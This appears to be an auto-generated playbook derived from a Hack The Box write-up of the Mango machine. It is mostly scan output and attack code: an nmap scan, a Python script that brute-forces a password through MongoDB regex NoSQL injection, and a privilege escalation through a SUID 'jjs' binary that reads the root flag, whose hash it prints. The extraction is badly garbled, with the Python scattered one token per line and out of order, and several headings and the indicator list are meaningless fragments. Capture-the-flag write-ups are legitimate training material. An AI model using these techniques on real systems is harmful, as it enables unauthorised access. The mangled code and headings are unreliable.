# Mango - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E4690CDF5B046AAF`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Mango/mango-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Mango/mango-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `scripting`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Mango - Write-up.

## Concept

Reproduce the documented solution for Mango - Write-up and recover the flag.

## Objective

Reproduce the documented solution for Mango - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- :
- 2020-08-06
- results, one of the scripts discloses us a subdomain.
- I adapted one script to bruteforce the password of a given account.

## Tools

nmap, python, file, openssl

## Phases

### analysis: :

, → , →

**Expected:** # Nmap 7.80 scan initiated Thu Mar 26 23:50:11 2020 as: nmap -A -oA nmap_full {target_ip}
Nmap scan report for {target_ip}
Host is up (0.031s latency).
Not shown: 997 closed ports
PORT
STATE SERVICE VERSION
22/tcp open ssh
OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|
2048 a8:8f:d9:6f:a6:e4:ee:56:e3:ef:54:54:6d:56:0c:f5 (RSA)
|
256 6a:1c:ba:89:1e:b0:57:2f:fe:63:e1:61:72:89:b4:cf (ECDSA)
|_ 256 90:70:fb:6f:38:ae:dc:3b:0b:31:68:64:b0:4e:7d:c9 (ED25519)
80/tcp open http
Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: 403 Forbidden
443/tcp open ssl/http Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Mango | Search Base
| ssl-cert: Subject: commonName=staging-order.mango.htb/organizationName=Mango Prv
Ltd./stateOrProvinceName=None/countryName=IN
...
| Not valid before: 2019-09-27T14:21:19
|_Not valid after: 2020-09-26T14:21:19
|_ssl-date: TLS randomness does not represent time
| tls-alpn:
|_ http/1.1
No exact OS matches for host (If you know what OS is running on it, see
https://nmap.org/submit/ ).
...
TCP/IP fingerprint:
OS:SCAN(V=7.80%E=4%D=3/26%OT=22%CT=1%CU=31997%PV

### analysis: 2020-08-06

, →

**Expected:** OS:T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A
OS:=Z%F=R%O=%RD=0%Q=)T7(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=0%Q=)U1(R=Y%D
OS:F=N%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=4
OS:0%CD=S)
...
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
...
TRACEROUTE (using port 1025/tcp)
HOP RTT
ADDRESS
1
33.10 ms {target_ip}
2
33.13 ms {target_ip}
...
OS and Service detection performed. Please report any incorrect results at
https://nmap.org/submit/ .
...
# Nmap done at Thu Mar 26 23:50:39 2020 -- 1 IP address (1 host up) scanned in 28.40 seconds

### analysis: results, one of the scripts discloses us a subdomain.

→ ,

**Expected:** | ssl-cert: Subject: commonName=staging-order.mango.htb/organizationName=Mango Prv
Ltd./stateOrProvinceName=None/countryName=IN

### exploitation: I adapted one script to bruteforce the password of a given account.

, → , →

```python
import
requests
import
urllib3
import
string
import
urllib
urllib3.disable_warnings()
```

**Expected:** username=
"mango"
password=
""
u=
"http://staging-order.mango.htb/"
headers={
'content-type'
:
'application/x-www-form-urlencoded'
}
...
True
:
while
c
string.printable:
for
in
c
[
'*'
,
'+'
,
'.'
,
'?'
,
'|'
,
'&'
,
'$'
]:
if
not in
payload=
'username=
%s
&password[$regex]=ˆ
%s
&login=login'
% (username, password + c)
r = requests.post(u, data = payload, headers = headers, verify =
False
,
allow_redirects =
False
)
...
'Log in for ordering Sweet & Juicy Mango.'
r.text
r.status_code ==
if
not in
or
302
:
...
print
(
"Found one more char :
%s
"
% (password+c))
password += c

### analysis: binary on the file system.

, →

**Expected:** admin@mango:/home/admin$ ls -lh $(which jjs)
lrwxrwxrwx 1 root root 21 Sep 27 14:15 /usr/bin/jjs -> /etc/alternatives/jjs
admin@mango:/home/admin$ ls -lh /etc/alternatives/jjs
lrwxrwxrwx 1 root root 42 Sep 27 14:15 /etc/alternatives/jjs ->
/usr/lib/jvm/java-11-openjdk-amd64/bin/jjs
...
admin@mango:/home/admin$ ls -lh /usr/lib/jvm/java-11-openjdk-amd64/bin/jjs
-rwsr-sr-- 1 root admin 11K Jul 18 2019 /usr/lib/jvm/java-11-openjdk-amd64/bin/jjs

### flag_recovery: this to read the root flag.

, → , →

**Expected:** $ echo "Java.type('java.lang.Runtime').getRuntime().exec('cp /root/root.txt
/tmp/.noraj/noraj.txt').waitFor()" | jjs
...
$ echo "Java.type('java.lang.Runtime').getRuntime().exec('chmod g+rw
/tmp/.noraj/noraj.txt').waitFor()" | jjs
...
$ cat /tmp/.noraj/noraj.txt
8a8ef79a7a2fbb01ea81688424e9ab15

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Mango/mango-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Mango/mango-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
